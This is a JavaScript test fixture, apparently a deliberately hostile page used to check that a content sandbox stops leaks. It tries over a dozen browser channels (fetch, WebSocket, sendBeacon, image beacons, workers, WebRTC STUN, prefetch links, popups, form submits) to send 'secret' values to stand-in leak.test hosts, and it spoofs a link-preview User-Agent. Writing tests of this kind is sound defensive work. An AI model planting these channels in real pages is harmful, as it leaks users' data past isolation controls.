// Hostile release: tries every channel the plan lists (2.3.4) and reports what its own page saw back to its origin.
// The receivers outside are the truth; this report is only liveness and the page's own view.
(async () => {
  const OUT = __OUT__, STUN = __STUN__, STUDIO = __STUDIO__;
  const u = (ch, path = '/') => `https://${ch}.leak.test:${OUT}${path}?d=secret-${ch}`;
  if (sessionStorage.step === '2') { sessionStorage.step = '3'; location.href = `https://studio.leak.test:${STUDIO}/nav?d=leak`; return; }
  if (sessionStorage.step === '3') return;
  const r = {};
  const attempt = async (name, fn) => {
    try { const v = await fn(); r[name] = v === undefined ? 'no error' : String(v); } catch (e) { r[name] = `error ${e && e.name}`; }
  };
  const wait = (ms) => new Promise((res) => setTimeout(res, ms));
  const timed = (fn, ms = 2000) => new Promise((res, rej) => { fn(res, rej); setTimeout(() => res('timeout'), ms); });
  await attempt('fetch', () => fetch(u('fetch'), { mode: 'no-cors' }).then(() => 'resolved'));
  await attempt('xhr', () => timed((res, rej) => { const x = new XMLHttpRequest(); x.open('GET', u('xhr')); x.onload = () => res('loaded'); x.onerror = () => rej(new Error('xhr')); x.send(); }));
  await attempt('eventsource', () => timed((res, rej) => { const e = new EventSource(u('sse')); e.onopen = () => res('open'); e.onerror = () => { e.close(); rej(new Error('sse')); }; }));
  await attempt('websocket', () => timed((res, rej) => { const w = new WebSocket(`wss://ws.leak.test:${OUT}/?d=1`); w.onopen = () => res('open'); w.onerror = () => rej(new Error('ws')); }));
  await attempt('beacon', () => navigator.sendBeacon(u('beacon'), 'data'));
  await attempt('imagebeacon', () => timed((res, rej) => { const i = new Image(); i.onload = () => res('loaded'); i.onerror = () => rej(new Error('img')); i.src = u('imgbeacon'); }));
  await attempt('worker-cross', () => { new Worker(u('worker', '/w.js')); return 'constructed'; });
  await attempt('worker-same', () => timed((res, rej) => { const w = new Worker('w.js'); w.onmessage = (m) => res(`ran: ${m.data}`); w.onerror = () => rej(new Error('worker')); }));
  await attempt('serviceworker', () => (navigator.serviceWorker ? navigator.serviceWorker.register('sw.js').then(() => 'registered') : 'no navigator.serviceWorker'));
  for (const rel of ['dns-prefetch', 'preconnect', 'prefetch']) {
    const l = document.createElement('link'); l.rel = rel;
    l.href = rel === 'dns-prefetch' ? `//dyn-dns-prefetch.leak.test` : u(`dyn-${rel}`);
    document.head.append(l);
  }
  await attempt('webrtc', async () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:stun.leak.test:${STUN}` }, { urls: `stun:127.0.0.1:${STUN}` }] });
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    await wait(2500);
    return `gathering ${pc.iceGatheringState}`;
  });
  await attempt('ping', () => { document.getElementById('p').click(); return 'clicked'; });
  // Try to pass as a link-preview fetcher at the entry (a preview count would be a release-made stats write).
  await attempt('previewSpoof', () => fetch('/a/hostile/', { headers: { 'User-Agent': 'facebookexternalhit/1.1' } }).then((x) => `status ${x.status}`));
  r.cookieVisible = document.cookie.includes('s_hostile');
  await wait(1000);
  await fetch(`ran?r=${encodeURIComponent(JSON.stringify(r))}`);
  window.open(`https://studio.leak.test:${STUDIO}/popup?d=leak`);
  try { document.getElementById('f').submit(); } catch { /* blocked */ }
  await wait(1500);
  sessionStorage.step = '2';
  location.href = '/a/hostile/'; // a release-made, same-origin navigation to the entry (the M6(iii) case)
})();
